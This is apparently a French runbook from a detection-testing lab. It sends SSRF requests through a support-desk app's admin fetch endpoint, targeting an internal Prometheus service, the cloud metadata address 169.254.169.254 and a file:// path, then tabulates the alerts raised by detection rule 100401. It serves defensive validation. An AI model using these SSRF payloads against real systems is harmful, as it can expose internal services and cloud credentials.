# Runbook -- RB-05 SSRF via l'administration

Référence : `attacks/attack-plans/AP-05-ssrf.md`.

## Prérequis

- Pile applicative démarrée, règle 100401 chargée.
- Session authentifiée avec un compte administrateur (`admin@supportdesk.local` / `Admin_123`, ou `helpdesk@supportdesk.local` / `Help_123`).
- Prometheus accessible sur le réseau Docker (`prometheus:9090`) pour la cible interne.

## Commandes

```bash
BASE=http://localhost:3000
JAR=/tmp/cookies-rb05.txt
rm -f "$JAR"
curl -s -c "$JAR" -d "email=admin@supportdesk.local&password=Admin_123" "$BASE/login" -o /dev/null

# 1. Cible interne au réseau Docker (service Prometheus du projet) -- doit déclencher 100401
curl -s -b "$JAR" -d "url=http://prometheus:9090/api/v1/targets" "$BASE/admin/fetch" -o /dev/null

# 2. Service de métadonnées cloud (adresse link-local) -- doit déclencher 100401
curl -s -b "$JAR" -d "url=http://169.254.169.254/latest/meta-data/" "$BASE/admin/fetch" -o /dev/null

# 3. Lecture de fichier local via le schéma file:// -- doit déclencher 100401
curl -s -b "$JAR" -d "url=file:///etc/hostname" "$BASE/admin/fetch" -o /dev/null

# 4. Référence (cible externe légitime) -- NE DOIT PAS déclencher 100401
curl -s -b "$JAR" -d "url=https://example.com" "$BASE/admin/fetch" -o /dev/null
```

## Exécution automatisée

```bash
python attacks/run-scenarios.py RB-05
```

Mêmes requêtes que ci-dessus, avec une `X-Forwarded-For` dédiée ; le script attend les alertes dans l'indexer et calcule les délais.

## Observations attendues

| Étape | Cible | Attendu |
|---|---|---|
| 1 | `prometheus:9090` | Alerte 100401 (niveau 10) |
| 2 | `169.254.169.254` | Alerte 100401 (niveau 10) |
| 3 | `file:///etc/hostname` | Alerte 100401 (niveau 10) |
| 4 | `example.com` | Aucune alerte 100401 (vérifie l'absence de faux positif sur un usage légitime) |

## Résultat obtenu (05/11/2026)

Exécution du 05/11/2026 sur la pile complète (`docker compose up -d --wait`, Docker Desktop Windows 11), par `python attacks/run-scenarios.py` qui envoie exactement les requêtes du bloc ci-dessus avec une `X-Forwarded-For` propre au scénario. Résultats bruts : `attacks/results/scenarios-20261105T100855Z.json`. Horodatages UTC, horloge de la VM Docker (application et manager) ; délai de détection = horodatage de l'alerte (manager) − horodatage de la ligne de log. `source_ip` : `203.0.113.15`, session `admin`.

| Étape | Réponse de l'application | Alerte obtenue | Délai | Conforme |
|---|---|---|---|---|
| 1 `http://prometheus:9090/...` | `Admin fetch returned 200` : la cible interne a **répondu** (SSRF effective) | 100401 (10) | 0,90 s | Oui |
| 2 `http://169.254.169.254/...` | `fetch failed` (pas de service de métadonnées en local) | 100401 (10) | 0,87 s | Oui |
| 3 `file:///etc/hostname` | `fetch failed` (schéma non supporté par `fetch`) | 100401 (10) | 0,87 s | Oui |
| 4 `https://example.com` (témoin négatif) | `Admin fetch returned 200` | Aucune | – | Oui |

Observation : la détection porte sur la **tentative** (contenu de `body`), pas sur son succès : les étapes 2 et 3 échouent côté application mais sont bien signalées. Le témoin négatif confirme l'absence de faux positif sur une URL externe légitime.

## Nettoyage

Aucun état à nettoyer. Noter si la requête vers `example.com` échoue pour une raison réseau indépendante (pas d'accès sortant depuis le conteneur) : dans ce cas, utiliser un service interne légitime connu (par exemple `grafana:3000`) comme témoin négatif à la place.
